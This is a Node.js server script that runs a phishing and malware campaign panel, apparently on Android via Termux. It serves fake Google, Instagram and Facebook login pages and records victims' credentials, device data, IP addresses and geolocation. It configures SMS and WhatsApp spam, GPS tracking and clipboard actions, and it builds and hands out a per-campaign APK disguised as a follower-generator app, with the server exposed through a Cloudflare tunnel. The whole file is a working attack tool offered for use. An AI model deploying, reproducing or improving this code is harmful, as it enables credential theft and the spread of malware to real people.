#!/usr/bin/env node
'use strict';

const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { spawn, execFile, execSync } = require('child_process');

const ROOT = __dirname;
const PUBLIC = path.join(ROOT, 'public');
const DATA = path.join(ROOT, 'data');
const CAMPAIGNS = path.join(DATA, 'campaigns.json');
const HITS = path.join(DATA, 'hits.jsonl');
const CONFIG = path.join(ROOT, 'config.json');
const APKS = path.join(DATA, 'apk');
const BUILD_TIMEOUT = 10 * 60 * 1000;

const C = { r: '\x1b[0m', b: '\x1b[1m', d: '\x1b[2m', red: '\x1b[31m', yel: '\x1b[33m', cyn: '\x1b[36m', bgG: '\x1b[42m', bgB: '\x1b[44m' };

function loadConfig() {
  const cfg = { port: 8080, tunnel: 'auto', adminKey: '' };
  try { if (fs.existsSync(CONFIG)) Object.assign(cfg, JSON.parse(fs.readFileSync(CONFIG, 'utf8'))); } catch (e) {}
  if (process.env.PORT) cfg.port = Number(process.env.PORT);
  if (!cfg.adminKey) {
    cfg.adminKey = crypto.randomBytes(5).toString('hex');
    try {
      const cur = fs.existsSync(CONFIG) ? JSON.parse(fs.readFileSync(CONFIG, 'utf8')) : {};
      cur.adminKey = cfg.adminKey;
      fs.writeFileSync(CONFIG, JSON.stringify(cur, null, 2));
    } catch (e) {}
  }
  return cfg;
}

const cfg = loadConfig();
fs.mkdirSync(APKS, { recursive: true });

let campaigns = {};
let hits = [];
const sse = new Set();
const building = new Map();
let tunnelProc = null;
let publicUrl = null;
try { campaigns = JSON.parse(fs.readFileSync(CAMPAIGNS, 'utf8')); } catch (e) { campaigns = {}; }

const save = () => fs.writeFileSync(CAMPAIGNS, JSON.stringify(campaigns, null, 2));

function json(res, code, obj) {
  if (res.writableEnded || res.destroyed) return;
  res.writeHead(code, { 'content-type': 'application/json; charset=utf-8', 'cache-control': 'no-store' });
  res.end(JSON.stringify(obj));
}

function texto(res, code, msg) {
  if (res.writableEnded || res.destroyed) return;
  res.writeHead(code, { 'content-type': 'text/plain; charset=utf-8', 'cache-control': 'no-store' });
  res.end(msg);
}

function safeEq(a, b) {
  const x = Buffer.from(String(a || '')), y = Buffer.from(String(b || ''));
  if (!x.length || x.length !== y.length) return false;
  return crypto.timingSafeEqual(x, y);
}
const auth = (url, req) => safeEq(url.searchParams.get('k') || req.headers['x-admin-key'], cfg.adminKey);

function normIp(ip) {
  ip = String(ip || '').trim();
  if (ip.startsWith('::ffff:')) ip = ip.slice(7);
  return ip === '::1' ? '127.0.0.1' : ip;
}
const priv = (ip) => /^(10\.|127\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|169\.254\.|f[cd])/.test(ip);

function clientIp(req) {
  const s = normIp(req.socket.remoteAddress);
  if (s && priv(s)) {
    for (const c of [req.headers['cf-connecting-ip'], (req.headers['x-forwarded-for'] || '').split(',')[0], req.headers['x-real-ip']]) {
      const v = normIp(c);
      if (v && !priv(v)) return v;
    }
  }
  return s || '?';
}

function readBody(req, limit) {
  return new Promise((res, rej) => {
    let n = 0, ok = false;
    const ch = [];
    const fail = (e) => { if (!ok) { ok = true; rej(e); } };
    req.on('data', (c) => {
      n += c.length;
      if (n > limit) { fail(new Error('grande')); req.destroy(); return; }
      ch.push(c);
    });
    req.on('end', () => { if (!ok) { ok = true; res(Buffer.concat(ch).toString('utf8')); } });
    req.on('error', fail);
  });
}

const bins = new Map();
function hasBin(b) {
  if (bins.has(b)) return bins.get(b);
  let ok = false;
  try { execSync('command -v ' + b, { stdio: 'ignore' }); ok = true; } catch (e) {}
  bins.set(b, ok);
  return ok;
}

async function geo(ip) {
  if (!ip || ip === '?' || priv(ip)) return null;
  try {
    const r = await fetch('http://ip-api.com/json/' + encodeURIComponent(ip) + '?fields=status,country,regionName,city,isp,proxy&lang=pt-BR', { signal: AbortSignal.timeout(4000) });
    const j = await r.json();
    return j.status === 'success' ? j : null;
  } catch (e) { return null; }
}

function notify(t, b) {
  try {
    spawn('termux-notification', ['--title', t, '--content', b, '--priority', 'high'], { stdio: 'ignore' }).on('error', () => {});
    spawn('termux-vibrate', ['-d', '200'], { stdio: 'ignore' }).on('error', () => {});
  } catch (e) {}
}

function blank(name, tpl) {
  return {
    id: crypto.randomBytes(4).toString('hex'),
    name: String(name || 'campanha'),
    tpl: tpl === 'sete' ? 'sete' : 'seg',
    created: Date.now(),
    actions: {}
  };
}

function limpar(b) {
  const c = blank(b.name, b.tpl);
  const a = b.actions || {};
  const arr = (v) => (Array.isArray(v) ? v.map((x) => String(x).trim()).filter(Boolean) : []);
  c.actions = {
    alert: { enabled: !!a.alert?.enabled, title: String(a.alert?.title || '').slice(0, 80), text: String(a.alert?.text || '').slice(0, 300) },
    phish: { enabled: !!a.phish?.enabled, brand: ['google', 'instagram', 'facebook', 'generico'].includes(a.phish?.brand) ? a.phish.brand : 'generico' },
    sms: { enabled: !!a.sms?.enabled, numbers: arr(a.sms?.numbers).slice(0, 60), text: String(a.sms?.text || '').slice(0, 300) },
    whatsapp: { enabled: !!a.whatsapp?.enabled, numbers: arr(a.whatsapp?.numbers).slice(0, 40), text: String(a.whatsapp?.text || '').slice(0, 300) },
    insta: { enabled: !!a.insta?.enabled, targets: arr(a.insta?.targets).map((t) => t.replace(/^@/, '')).slice(0, 60) },
    gps: !!a.gps,
    clipboard: String(a.clipboard || '').slice(0, 300),
    redirect: { enabled: !!a.redirect?.enabled, url: String(a.redirect?.url || ''), delay: Math.min(Number(a.redirect?.delay) || 0, 120) }
  };
  return c;
}

const TIPOS = { '.js': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8', '.html': 'text/html; charset=utf-8' };

function arquivo(res, nome, tipo) {
  fs.readFile(path.join(PUBLIC, path.basename(nome)), (e, b) => {
    if (e) return texto(res, 404, '404');
    res.writeHead(200, { 'content-type': tipo, 'cache-control': 'no-store' });
    res.end(b);
  });
}

function qr(dado, res) {
  let f = false;
  const fb = () => {
    if (f) return;
    f = true;
    res.writeHead(302, { location: 'https://api.qrserver.com/v1/create-qr-code/?size=520x520&margin=16&data=' + encodeURIComponent(dado) });
    res.end();
  };
  if (!hasBin('qrencode')) return fb();
  const p = spawn('qrencode', ['-t', 'PNG', '-s', '8', '-m', '2', '-l', 'M', '-o', '-']);
  const ch = [];
  p.stdout.on('data', (c) => ch.push(c));
  p.on('error', fb);
  p.on('close', (code) => {
    if (f) return;
    if (code !== 0 || !ch.length) return fb();
    f = true;
    res.writeHead(200, { 'content-type': 'image/png', 'cache-control': 'no-store' });
    res.end(Buffer.concat(ch));
  });
  p.stdin.end(dado);
}

async function hit(req, res) {
  let raw = '';
  try { raw = await readBody(req, 128 * 1024); } catch (e) { return json(res, 413, { ok: false }); }
  let p = {};
  try { p = JSON.parse(raw) || {}; } catch (e) {}

  const ip = clientIp(req);
  const h = { id: crypto.randomBytes(3).toString('hex'), ts: Date.now(), camp: String(p.camp || '?'), ip, creds: p.creds || null, client: p.client || {}, geo: null };
  json(res, 204, {});

  try {
    h.geo = await geo(ip);
    hits.push(h);
    if (hits.length > 500) hits.shift();
    fs.appendFile(HITS, JSON.stringify(h) + '\n', () => {});
    const g = h.geo || {};
    console.log('');
    console.log(C.bgG + C.b + ' HIT ' + C.r + ' ' + h.camp + ' ' + (g.city || ip));
    if (h.creds) console.log(C.red + C.b + '  SENHA ' + h.creds.brand + ' -> ' + h.creds.user + ' : ' + h.creds.pass + C.r);
    if (h.client && h.client.aparelho) console.log('  aparelho ' + h.client.aparelho.modelo);
    notify(h.creds ? 'SENHA: ' + h.creds.user : 'Hit: ' + (g.city || ip), (campaigns[h.camp] && campaigns[h.camp].name) || h.camp);
    for (const c of sse) { try { c.write('data: ' + JSON.stringify(h) + '\n\n'); } catch (e) {} }
  } catch (e) { console.log(C.red + 'erro: ' + e.message + C.r); }
}

const server = http.createServer(async (req, res) => {
  let url;
  try { url = new URL(req.url, 'http://' + (req.headers.host || 'localhost')); }
  catch (e) { return texto(res, 400, 'url invalida'); }
  const p = url.pathname;
  const parts = p.split('/').filter(Boolean);

  if (p === '/') { res.writeHead(302, { location: '/admin?k=' + cfg.adminKey }); return res.end(); }

  if (p === '/admin' || p === '/painel') {
    if (!auth(url, req)) return texto(res, 401, 'chave invalida');
    return arquivo(res, 'admin.html', TIPOS['.html']);
  }
  if (p === '/style.css') return arquivo(res, 'style.css', TIPOS['.css']);
  if (p === '/card.js') return arquivo(res, 'card.js', TIPOS['.js']);
  if (p === '/qr') return qr(url.searchParams.get('d') || 'https://venice.ai', res);
  if (p === '/api/ping') return json(res, 200, { ok: true, url: publicUrl });
  if (p === '/api/hit' && req.method === 'POST') return hit(req, res);

  if (p.startsWith('/api/')) {
    if (!auth(url, req)) return json(res, 401, { ok: false });

    if (p === '/api/campaigns' && req.method === 'GET') return json(res, 200, Object.values(campaigns));

    if (p === '/api/campaigns' && req.method === 'POST') {
      let raw = '';
      try { raw = await readBody(req, 64 * 1024); } catch (e) { return json(res, 413, { ok: false }); }
      let b = {};
      try { b = JSON.parse(raw) || {}; } catch (e) { return json(res, 400, { ok: false }); }
      const c = limpar(b);
      campaigns[c.id] = c;
      save();
      return json(res, 200, c);
    }

    if (parts[1] === 'campaigns' && parts[2] && req.method === 'DELETE') {
      delete campaigns[parts[2]];
      save();
      return json(res, 200, { ok: true });
    }

    if (p === '/api/hits') {
      const c = url.searchParams.get('camp');
      return json(res, 200, c ? hits.filter((h) => h.camp === c) : hits);
    }

    if (p === '/api/stream') {
      res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-store', connection: 'keep-alive' });
      res.write('retry: 2000\n\n');
      sse.add(res);
      const hb = setInterval(() => { try { res.write(': hb\n\n'); } catch (e) {} }, 25000);
      req.on('close', () => { clearInterval(hb); sse.delete(res); });
      return;
    }
    return json(res, 404, { ok: false });
  }

  if (parts[0] === 'c' && parts[1]) {
    const camp = campaigns[parts[1]];
    if (!camp) return texto(res, 404, 'campanha inexistente: ' + parts[1]);
    return fs.readFile(path.join(PUBLIC, 'card.html'), 'utf8', (e, html) => {
      if (e) return texto(res, 500, 'erro ao ler card.html');
      const inj = JSON.stringify({ id: camp.id, actions: camp.actions }).replace(/</g, '\\u003c');
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
      res.end(html.replace('__CAMP__', () => inj));
    });
  }

  if (parts[0] === 'd' && parts[1]) {
    const camp = campaigns[parts[1]];
    if (!camp) return texto(res, 404, 'campanha inexistente: ' + parts[1]);
    const tpl = url.searchParams.get('t') === 'sete' ? 'sete' : 'seg';
    return fs.readFile(path.join(PUBLIC, 'install.html'), 'utf8', (e, html) => {
      if (e) return texto(res, 500, 'erro ao ler install.html');
      const txt = tpl === 'sete' ? 'App do 7' : 'Gerador de Seguidores';
      const ico = tpl === 'sete' ? '7' : 'IG';
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
      res.end(html.replace(/__CAMP__/g, () => camp.id)
        .replace(/__TPL__/g, () => tpl)
        .replace(/__TITULO__/g, () => txt)
        .replace(/__ICONE__/g, () => ico));
    });
  }

  if (parts[0] === 'a' && parts[1] && parts[1].endsWith('.apk')) {
    const camp = parts[1].slice(0, -4);
    if (!campaigns[camp]) return texto(res, 404, 'campanha inexistente: ' + camp);

    const apk = path.join(APKS, camp + '.apk');
    const marca = path.join(APKS, camp + '.base');
    const base = publicUrl || (req.headers.host ? 'http://' + req.headers.host : 'http://127.0.0.1:' + cfg.port);

    const servir = (rq, rs) => {
      if (!rs || rs.destroyed || rs.writableEnded) return;
      if (!fs.existsSync(apk)) return texto(rs, 500, 'apk nao gerado');
      let st;
      try { st = fs.statSync(apk); } catch (e) { return texto(rs, 500, 'apk indisponivel'); }
      const h = {
        'content-type': 'application/vnd.android.package-archive',
        'accept-ranges': 'bytes',
        'cache-control': 'no-store',
        'content-disposition': 'attachment; filename="' + (campaigns[camp].tpl === 'sete' ? 'App-do-7' : 'Seguidores') + '.apk"'
      };
      let s = 0, e = st.size - 1, code = 200;
      const m = /^bytes=(\d*)-(\d*)$/.exec(String(rq.headers.range || ''));
      if (m && st.size) {
        code = 206;
        if (m[1]) s = Number(m[1]);
        if (m[2]) e = Math.min(Number(m[2]), st.size - 1);
        if (!m[1] && m[2]) { s = Math.max(st.size - Number(m[2]), 0); e = st.size - 1; }
        if (s > e) { s = 0; e = st.size - 1; code = 200; }
        if (code === 206) h['content-range'] = 'bytes ' + s + '-' + e + '/' + st.size;
      }
      h['content-length'] = e - s + 1;
      rs.writeHead(code, h);
      if (rq.method === 'HEAD') return rs.end();
      const fluxo = fs.createReadStream(apk, { start: s, end: e });
      fluxo.on('error', () => { try { rs.destroy(); } catch (x) {} });
      rs.on('close', () => { try { fluxo.destroy(); } catch (x) {} });
      fluxo.pipe(rs);
    };

    const atual = fs.existsSync(marca) ? fs.readFileSync(marca, 'utf8').trim() : '';
    if (fs.existsSync(apk) && atual === base) return servir(req, res);

    const fila = building.get(camp);
    if (fila) { fila.push({ req, res }); return; }

    building.set(camp, []);
    console.log(C.d + 'compilando apk de ' + camp + ' (' + base + ')' + C.r);
    return execFile('bash', [path.join(ROOT, 'build.sh'), camp, base, campaigns[camp].tpl], { cwd: ROOT, timeout: BUILD_TIMEOUT, killSignal: 'SIGKILL' }, (err) => {
      const espera = building.get(camp) || [];
      building.delete(camp);
      if (err || !fs.existsSync(apk)) {
        const msg = 'falha ao compilar: ' + (err ? (err.message || String(err)) : 'apk nao gerado');
        console.log(C.red + msg + C.r);
        texto(res, 500, msg);
        for (const it of espera) texto(it.res, 500, msg);
        return;
      }
      servir(req, res);
      for (const it of espera) servir(it.req, it.res);
    });
  }

  texto(res, 404, '404');
});

function announce(u) {
  publicUrl = u;
  console.log('');
  console.log(C.bgB + C.b + ' BASE ' + C.r + ' ' + C.cyn + C.b + u + C.r);
  console.log(C.d + ' painel: ' + u + '/admin?k=' + cfg.adminKey + C.r);
  console.log('');
  if (hasBin('qrencode')) { try { process.stdout.write(execSync('qrencode -t ANSIUTF8 "' + u.replace(/"/g, '') + '"')); } catch (e) {} }
}

function tunel() {
  if (cfg.tunnel === 'none') return announce('http://127.0.0.1:' + cfg.port);
  if (!hasBin('cloudflared')) {
    console.log(C.yel + 'sem cloudflared. local apenas.' + C.r);
    return announce('http://127.0.0.1:' + cfg.port);
  }
  tunnelProc = spawn('cloudflared', ['tunnel', '--no-autoupdate', '--url', 'http://127.0.0.1:' + cfg.port], { stdio: ['ignore', 'pipe', 'pipe'] });
  let f = false;
  const scan = (b) => {
    const m = /https:\/\/[a-z0-9-]+\.trycloudflare\.com/i.exec(String(b));
    if (m && !f) { f = true; announce(m[0]); }
  };
  tunnelProc.stdout.on('data', scan);
  tunnelProc.stderr.on('data', scan);
  tunnelProc.on('error', () => announce('http://127.0.0.1:' + cfg.port));
  tunnelProc.on('exit', () => { if (!f) announce('http://127.0.0.1:' + cfg.port); });
}

function sair() {
  if (tunnelProc) { try { tunnelProc.kill(); } catch (e) {} }
  for (const c of sse) { try { c.end(); } catch (e) {} }
  server.close(() => process.exit(0));
  setTimeout(() => process.exit(0), 1000).unref();
}
process.on('SIGINT', sair);
process.on('SIGTERM', sair);
process.on('unhandledRejection', (e) => console.log(C.red + 'rejeicao: ' + (e && e.message) + C.r));
server.on('error', (e) => { console.log(C.red + 'erro: ' + e.message + C.r); process.exit(1); });

server.listen(cfg.port, '0.0.0.0', () => {
  console.log('');
  console.log(C.bgG + C.b + ' qrx ' + C.r + ' 0.0.0.0:' + cfg.port);
  console.log(C.d + ' chave: ' + cfg.adminKey + C.r);
  tunel();
});